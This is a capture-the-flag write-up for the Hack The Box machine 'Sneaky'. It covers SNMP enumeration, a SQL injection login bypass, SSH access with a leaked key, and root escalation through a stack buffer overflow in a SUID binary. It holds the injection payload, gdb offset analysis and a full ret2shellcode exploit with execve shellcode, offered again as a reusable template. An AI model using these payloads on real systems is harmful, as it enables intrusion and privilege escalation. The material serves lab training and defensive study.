# Sneaky

![image.png](image.png)

# Context

Lab link: [https://app.hackthebox.com/machines/Sneaky](https://app.hackthebox.com/machines/Sneaky)

Suggested tools: `nmap`, `snmpwalk`, `curl`, `gdb`, `capstone`, `objdump`, `checksec`, `ssh`, `python3`

Tactics: Reconnaissance → Discovery → Initial Access → Credential Access → Privilege Escalation

# Scenario

Sneaky, while not requiring many steps to complete, can be difficult for some users. It explores enumeration through SNMP and has a beginner level buffer overflow vulnerability which can be leveraged for privilege escalation.

# Questions

Q1- How many TCP ports are listening on Sneaky?

Answer: 1

Reason: Only `80/tcp` responded across the full port scan, running `Apache httpd 2.4.7` on `Ubuntu`, with the page title `Under Development!`. Everything else sits closed or filtered, which pushes enumeration toward the web root and, per the box's SNMP angle, toward UDP services nmap didn't check here.

```bash
$ nmap -sC -sV -p- sneaky.htb -v -oN nmap.txt
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-16 11:22 -0500
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
Discovered open port 80/tcp on 10.129.228.93
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-title: Under Development!
|_http-server-header: Apache/2.4.7 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
```

Q2- What UDP port in the top 1000 ports is listening on Sneaky?

Answer: `161`

Reason: `161/udp` is open running `snmp`, confirming the SNMP enumeration angle flagged in the box description.

```bash
$ sudo nmap -sU -p161 sneaky.htb -v -oN nmap_udp_161.txt
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-16 11:25 -0500
Host is up (0.029s latency).

PORT    STATE SERVICE
161/udp open  snmp
```

Q3- What is the admin user's name?

Answer: `thrasivoulos`

Reason: The SQLi dump on `/dev/login.php` returned two rows from the users table — `admin` (a role/group name, not a real account) and `thrasivoulos`, the actual system username tied to the leaked SSH key at `sshkeyforadministratordifficulttimes`.

```bash
$ curl -sk -X POST http://sneaky.htb/dev/login.php -d "name=admin&pass='%20or%201=1;--%20"
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.1//EN"
    "http://www.w3.org/TR/xhtml11/DTD/xhtml11.dtd">
<html xml:lang="ja" xmlns="http://www.w3.org/1999/xhtml">
<head>
<title>DevWebsite</title>
</head>
<body>
<h1>DevWebsite Login</h1>
<dt>
<dl>name: admin</dl>
</dt>
<dt>
<dl>name: thrasivoulos</dl>
</dt>
<p>
<p>
<p>
<p><center><a href="sshkeyforadministratordifficulttimes">My Key</a></center>
<p><center>Noone is ever gonna find this key :P</center>

</body>
</html>
```

Q4- What community string works to read tons of information about Sneaky?

Answer: `public`

Reason: SNMPv1 on `161/udp` accepted the default read-only community string `public` with no further authentication, returning the full system description, hostname, uptime, and ultimately the `ipAddressTable` that leaked the hidden IPv6 address and SSH service.

```bash
$ snmpwalk -v 1 -c public sneaky.htb
iso.3.6.1.2.1.1.1.0 = STRING: "Linux sneaky 4.4.0-75-generic ..."
iso.3.6.1.2.1.1.5.0 = STRING: "sneaky"
```

Q5- Submit the flag located in the `thrasivoulos` user's `home` directory.

Answer: REDACTED

Reason: The leaked RSA private key granted SSH access as `thrasivoulos` over the hidden IPv6 endpoint, confirmed via `id` as `uid=1000(thrasivoulos)`, with `user.txt` present directly in the home directory.

```bash
$ nmap -6 -sC -sV -p22 dead:beef::a0de:adff:fe10:50d9
Nmap scan report for dead:beef::a0de:adff:fe10:50d9
Host is up (0.028s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 5d:5d:2a:97:85:a1:20:e2:26:e4:13:54:58:d6:a4:22 (DSA)
|   2048 a2:00:0e:99:0f:d3:ed:b0:19:d4:6b:a8:b1:93:d9:87 (RSA)
|   256 e3:29:c4:cb:87:98:df:99:6f:36:9f:31:50:e3:b9:42 (ECDSA)
|_  256 e6:85:a8:f8:62:67:f7:01:28:a1:aa:00:b5:60:f2:21 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| address-info: 
|   IPv6 EUI-64: 
|     MAC address: 
|       address: a2:de:ad:10:50:d9
|_      manuf: Unknown

$ curl -o id_rsa http://sneaky.htb/dev/sshkeyforadministratordifficulttimes               

$ file id_rsa                                                                                                                     
id_rsa: PEM RSA private key
                                                                                                                                           
$ chmod 600 id_rsa

$ ssh -i id_rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa thrasivoulos@dead:beef::a0de:adff:fe10:50d9
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Welcome to Ubuntu 14.04.5 LTS (GNU/Linux 4.4.0-75-generic i686)

 * Documentation:  https://help.ubuntu.com/

  System information as of Wed Dec 16 18:18:27 EET 2026

  System load: 0.0               Memory usage: 4%   Processes:       176
  Usage of /:  43.8% of 3.32GB   Swap usage:   0%   Users logged in: 0

  Graph this data and manage this system at:
    https://landscape.canonical.com/

Your Hardware Enablement Stack (HWE) is supported until April 2019.
Last login: Sun May 14 20:22:53 2017 from dead:beef:1::1077
thrasivoulos@sneaky:~$ id
uid=1000(thrasivoulos) gid=1000(thrasivoulos) groups=1000(thrasivoulos),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),110(lpadmin),111(sambashare)
thrasivoulos@sneaky:~$ pwd
/home/thrasivoulos
thrasivoulos@sneaky:~$ cat user.txt 
REDACTED
```

Q6- What is the full path of the SetUID binary owned by `root` that is custom made for Sneaky?

Answer: `/usr/local/bin/chal`

Reason: `/usr/local/bin/chal` stands out from the standard SUID set — owned by `root`, set both `setuid` and `setgid` (`rws rws r-x`), 7.2KB, dated `May 4 2017`, clearly a purpose-built challenge binary rather than a stock Ubuntu utility.

```bash
thrasivoulos@sneaky:~$ find / -perm -4000 -type f 2>/dev/null
[...]
/usr/local/bin/chal

thrasivoulos@sneaky:~$ ls -lah /usr/local/bin/chal
-rwsrwsr-x 1 root root 7.2K May  4  2017 /usr/local/bin/chal
```

Q7- There is a buffer overflow in the `chal` binary. How many bytes into the user provided data is the data that overwrites EIP?

Answer: `362`

Reason: The destination buffer in `strcpy` sits exactly `362` bytes before the saved return address on the stack, confirmed two independent ways: a crash-boundary bisection test, and direct stack-frame arithmetic in `gdb`.

```bash
Step 1 — confirm the binary uses an unsafe copy function:
$ objdump -d /usr/local/bin/chal | grep -E "gets|strcpy|sprintf"
080482f0 <strcpy@plt>:
804843c:       e8 af fe ff ff          call   80482f0 <strcpy@plt>

Step 2 — confirm exploit mitigations are absent:
$ checksec --file=chal
RELRO           STACK CANARY      NX            PIE
Partial RELRO   No canary found   NX disabled   No PIE

Step 3 — baseline test, 200 bytes does not crash:
$ ./chal $(python3 -c "print('A'*200)")
(no crash, program returns normally)

Step 4 — bisect the input length to find the exact crash threshold:
$ ./chal $(python3 -c "print('A'*361)")
(no crash)

$ ./chal $(python3 -c "print('A'*362)")
zsh: segmentation fault  ./chal $(python3 -c "print('A'*362)")

This establishes 362 as the boundary where corruption first becomes fatal — strong evidence, but not yet definitive proof of the exact EIP offset, since a single-byte corruption of the saved return address's low byte (little-endian) could coincidentally still land on mapped memory and not crash, which would silently shift this number.

Step 5 — attempt to confirm with a non-repeating cyclic pattern instead of plain A's, to read the exact bytes landing in EIP:
$ gdb -q --args ./chal $(cyclic 362)
(gdb) run
Program received signal SIGSEGV, Segmentation fault.
0x00000000 in ?? ()
(gdb) info registers eip
eip            0x0                 0x0
(gdb) x/8xw $esp
0xffffcc18:     0xf7d80f5c      0xffffcc13      0xffffd060      0xffffccf0
0xffffcc28:     0x00000000      0xf7f8de34      0xffffcc13      0xffffd060

EIP crashed to literal 0x00000000, not a resolvable cyclic value — meaning the bytes loaded into EIP were not part of the cyclic pattern itself, so cyclic -l cannot be used here to reverse-lookup the offset. This crash alone is inconclusive about the precise byte count.

Step 6 — fall back to ground-truth stack layout analysis instead of crash inference. Set a breakpoint directly at the strcpy call site found in step 1:
$ gdb -q --args ./chal aaaabaaacaaadaaaeaaaf...
(gdb) break *0x804843c
Breakpoint 1 at 0x804843c
(gdb) run
Breakpoint 1, 0x0804843c in main ()
(gdb) info frame
Stack level 0, frame at 0xffffcc20:
 eip = 0x804843c in main; saved eip = 0xf7d80f5c
 Saved registers:
  ebp at 0xffffcc18, eip at 0xffffcc1c
(gdb) print $ebp
$1 = (void *) 0xffffcc18

This confirms the overflow happens directly inside main(), and pinpoints the exact memory address of the saved return address slot: 0xffffcc1c.

Step 7 — read the strcpy arguments directly off the stack at the call instruction (cdecl pushes arguments right-to-left, so the destination buffer, argument 1, sits at $esp):
(gdb) x/2xw $esp
0xffffcaa0:     0xffffcab2      0xffffceff

The first word, 0xffffcab2, is the destination buffer's address (argument 1 to strcpy). The second, 0xffffceff, is the source string's address.

Step 8 — compute the exact byte distance from buffer start to the saved return address:
saved return address location:  0xffffcc1c
buffer start address:           0xffffcab2
offset = 0xffffcc1c - 0xffffcab2 = 362 (decimal)
```

Q8- Submit the flag located in the `root` user's home directory.

Answer: REDACTED

Reason: The `ret2shellcode` stack-smashing exploit against the SUID binary `/usr/local/bin/chal` landed in the NOP sled and executed the embedded shellcode, spawning a shell with `euid=0(root)` while `uid` stayed `1000(thrasivoulos)` — confirming the SUID bit grants effective root without needing a real root password. `root.txt` was then readable directly from `/root`.

```bash
thrasivoulos@sneaky:~$ cat > test.py << EOF
> import subprocess
> 
> offset = 362  # bytes to saved EIP, confirmed via gdb frame math
> shellcode = (
>     b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3"
>     b"\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80"
> )
> ret_addr = b"\xb0\xf7\xff\xbf"  # 0xbffff7b0, lands inside NOP sled
> nop_sled = b"\x90" * (offset - len(shellcode))
> 
> payload = nop_sled + shellcode + ret_addr
> subprocess.call([b"/usr/local/bin/chal", payload])
> EOF
thrasivoulos@sneaky:~$ python3 test.py 
# id
uid=1000(thrasivoulos) gid=1000(thrasivoulos) euid=0(root) egid=0(root) groups=0(root),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),110(lpadmin),111(sambashare),1000(thrasivoulos)
# cat /root/root.txt
REDACTED
```

## Ret2shellcode Stack Resident Shellcode Execution

A stack buffer overflow normally lets you overwrite the saved return address. When the stack itself is still executable (NX disabled), you don't need to jump anywhere clever — you point execution back into your own payload, where shellcode is sitting on the stack. A NOP sled in front of the shellcode means the return address only has to land *somewhere close*, not on an exact byte.

**Conditions**

| # | Condition | HTB Sneaky |
| --- | --- | --- |
| 1 | Unsafe function overflow reachable (shared prerequisite with Classic Stack Buffer Overflow) | SUID binary `/usr/local/bin/chal`, offset to saved EIP = 362 bytes, confirmed via gdb frame math |
| 2 | Stack is executable (NX disabled) | Required — this is the defining condition that separates this from ret2libc |
| 3 | Shellcode embeddable in the payload itself | `execve("/bin/sh")` via int 0x80 syscalls, raw x86 bytes |
| 4 | Return address lands inside a NOP sled, not on exact shellcode byte | Sled (`\x90` × N) pads the payload front; execution slides forward into real code once it lands |
| 5 | Stack address roughly predictable (no/weak ASLR, or guessable range) | Return address `0xbffff7b0` |

**Score:** VIABLE (all 5 confirmable; binary executed shell successfully)

**Attack mechanics**

Payload = `NOP sled + shellcode + return address`.

1. Overflow the buffer past the saved EIP (offset 362 bytes)
2. Overwrite EIP with a guessed stack address landing inside the NOP sled
3. CPU executes NOPs sequentially, sliding forward until it reaches the embedded shellcode
4. Shellcode executes `execve("/bin/sh")`

No `libc` address resolution needed — the "function" being called is the attacker's own inlined shellcode, not an existing library function. This is the direct ancestor of ret2libc: the technique ret2libc was invented to replace once NX became standard.

**Payoff**

On a SUID binary, this doesn't just pop a shell — it pops a **root** shell (`euid=0`) while `uid` stays the invoking user, since the SUID bit grants the process root's effective privileges regardless of how execution got hijacked. `root.txt` read directly from `/root` after shell spawn.

**Detection / defensive note**

`checksec` showing `NX disabled` is the single biggest red flag on any binary accepting unsanitized input — audit for this on any production/SUID binary. A NOP sled's repeated `\x90` bytes are a static-analysis tell (byte-frequency/signature scanning) even though invisible at runtime.

### Ret2shellcode Stack Resident Shellcode Execution Script

```bash
"""
ret2shellcode template (32-bit, NX disabled, no canary, no PIE, ASLR off or weak).

Before reusing against a different binary/target, recalculate every value below:

- offset (362): distance from buffer start to the saved return address (EIP),
                specific to THIS vulnerable binary. Find via gdb frame math:
                break at the vulnerable call site (e.g. the strcpy call),
                run, then `info frame` to get the saved-eip address, and
                `x/2xw $esp` to get the destination buffer address — subtract
                buffer address from saved-eip address to get the offset.
                (A cyclic-pattern crash can also work, but only if EIP ends
                up holding a recognizable slice of the pattern — if the
                crash value looks like garbage/zero instead, fall back to
                the frame-math method above.)
- shellcode:    classic 32-bit execve("/bin/sh") syscall shellcode, no nulls.
                Reusable as-is for any 32-bit x86 Linux target — swap only
                if targeting a different architecture (x86_64 needs
                different registers/syscall numbers).
- return_addr:  a guessed stack address that lands anywhere inside the NOP
                sled. Find via the same gdb frame-math method used for the
                offset (x/2xw $esp at the vulnerable call site gives the
                buffer's address directly — reuse that as your target,
                little-endian packed). NOTE: this address can drift slightly
                between gdb/direct-shell/subprocess invocations due to
                argv/envp size differences, even with ASLR fully disabled —
                re-derive it under conditions as close as possible to how
                you'll actually deliver the final payload if the first
                guess crashes.
- "/usr/local/bin/chal":
                path to the vulnerable SUID binary on the target.

No brute-force loop needed here (unlike ret2libc) — this technique targets
the stack directly rather than randomized libc, so a single correct guess
within the NOP sled's range succeeds immediately when ASLR is off.
"""
import subprocess

offset = 362
shellcode = (
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3"
    b"\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80"
)
return_addr = b"\xb0\xf7\xff\xbf"  # 0xbffff7b0, lands inside NOP sled

nop_sled = b"\x90" * (offset - len(shellcode))

payload = nop_sled + shellcode + return_addr

subprocess.call([b"/usr/local/bin/chal", payload])

# DSM commentary
0x0:    xor     eax, eax          ; Zero EAX (EAX = 0). Avoids null bytes and prepares for later use as null pointer / syscall number base
0x2:    push    eax               ; Push null terminator (0) onto the stack
0x3:    push    0x68732f2f        ; Push "//sh" (little-endian: 2f 2f 73 68)
0x8:    push    0x6e69622f        ; Push "/bin" (little-endian: 2f 62 69 6e)
                                ; Stack now holds the string "/bin//sh\0"
0xd:    mov     ebx, esp          ; EBX = pointer to "/bin//sh" (filename argument for execve)
0xf:    mov     ecx, eax          ; ECX = 0 (argv = NULL)
0x11:   mov     edx, eax          ; EDX = 0 (envp = NULL)
0x13:   mov     al, 0xb           ; AL = 11 (syscall number for execve)
0x15:   int     0x80              ; Invoke kernel: execve("/bin//sh", NULL, NULL) — spawn shell
0x17:   xor     eax, eax          ; Zero EAX again
0x19:   inc     eax               ; EAX = 1 (syscall number for exit)
0x1a:   int     0x80              ; Invoke kernel: exit(0) — clean exit if execve fails
```

# Attack Chain

| Stage | Detail | MITRE |
| --- | --- | --- |
| Reconnaissance | Full TCP port scan found only `80/tcp` open (`Apache httpd 2.4.7`, title "Under Development!") | T1046 |
| Reconnaissance | UDP scan of top 1000 ports found `161/udp` open running `snmp` | T1046 |
| Discovery | `snmpwalk -v 1 -c public sneaky.htb` confirmed SNMPv1 with default read-only community string `public`, leaking hostname `sneaky`, kernel version, and contact `root` | T1046 |
| Discovery | Walked `ipAddressTable` OID (`1.3.6.1.2.1.4.34`), decoded raw decimal-byte index into hidden IPv6 address `dead:beef::a0de:adff:fe10:50d9` | T1018 |
| Initial Access | SQL injection auth bypass (`' or 1=1;--`) on `/dev/login.php` returned the full `users` table | T1190 |
| Credential Access | Dumped page revealed username `thrasivoulos` and a link to RSA private key at `/dev/sshkeyforadministratordifficulttimes` | T1552.001 |
| Initial Access | SSH login as `thrasivoulos` over the hidden IPv6 address using the leaked key (`-o PubkeyAcceptedAlgorithms=+ssh-rsa` for legacy compatibility) | T1021.004 |
| Discovery | `find / -perm -4000` identified custom SUID binary `/usr/local/bin/chal`, owned by `root` | T1548.001 |
| Privilege Escalation | Stack buffer overflow in `chal`'s `strcpy` call (offset `362` bytes to EIP, `NX disabled`, no canary, no PIE) exploited via `ret2shellcode` — NOP sled + `execve("/bin/sh")` shellcode, return address `0xbffff7b0` | T1068 |

## Attack Tree

```bash
HTB Sneaky (sneaky.htb)
│
├── 80/tcp -- Apache 2.4.7, "Under Development!"
│   └── /dev -- fake login form, POST to login.php
│       └── SQLi auth bypass (' or 1=1;--)
│           └── leaked username thrasivoulos + SSH key path
│               └── /dev/sshkeyforadministratordifficulttimes
│
├── 161/udp -- SNMPv1, community string "public"
│   └── snmpwalk ipAddressTable (1.3.6.1.2.1.4.34)
│       └── decoded hidden IPv6: dead:beef::a0de:adff:fe10:50d9
│           └── 22/tcp (IPv6 only) -- OpenSSH 6.6.1p1
│               └── ssh -i id_rsa thrasivoulos@dead:beef::a0de:adff:fe10:50d9
│                   └── shell as thrasivoulos
│                       │
│                       ├── /home/thrasivoulos/user.txt
│                       │   └── [REDACTED]
│                       │
│                       └── SUID /usr/local/bin/chal (strcpy overflow)
│                           └── ret2shellcode, offset 362, NOP sled + execve shellcode
│                               └── euid=0(root)
│                                   └── /root/root.txt
│                                       └── [REDACTED]
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Network | SNMP community string | public |
|  | Hidden IPv6 address | `dead:beef::a0de:adff:fe10:50d9` |
| Discovery | SUID binary | `/usr/local/bin/chal` |
| Credential Access | Leaked SSH private key | `/dev/sshkeyforadministratordifficulttimes` |
|  | Username | `thrasivoulos` |
| Privilege Escalation | Buffer overflow offset to EIP | 362 bytes |
|  | Return address (stack, lands in NOP sled) | `0xbffff7b0` |
| Flags | User flag | [REDACTED] |
|  | Root flag | [REDACTED] |

# Lab Insights

1. SNMP left at default settings is rarely treated as a serious attack surface because it's UDP, often skipped by shallow scans, and "just monitoring data" — but SNMPv1's plaintext community-string model means anyone who guesses `public` gets a structured dump of the entire host, including routing and interface tables that were never meant to be exposed externally. Here, that dump leaked a completely hidden IPv6 SSH endpoint, bypassing the IPv4-only firewall/service exposure entirely (T1046).
2. Authentication logic built on raw string concatenation into SQL queries is dangerous specifically at the auth boundary, not just on data-display endpoints — a successful injection there doesn't leak a row, it hands out a session outright. On `sneaky.htb`, a single `' or 1=1;--` payload against `/dev/login.php` collapsed the entire WHERE clause and dumped the full `users` table, credentials included, with zero valid credential knowledge required beforehand (T1190).
3. A SUID binary is only as safe as its weakest unsafe function call — `chal`'s dependence on `strcpy` with no canary, no PIE, and an executable stack turned a 362-byte offset into a direct path to `euid=0`. This is a reminder that privilege boundaries enforced by the SUID bit are meaningless once a memory-corruption bug inside that binary gives an attacker full control of execution flow (T1068).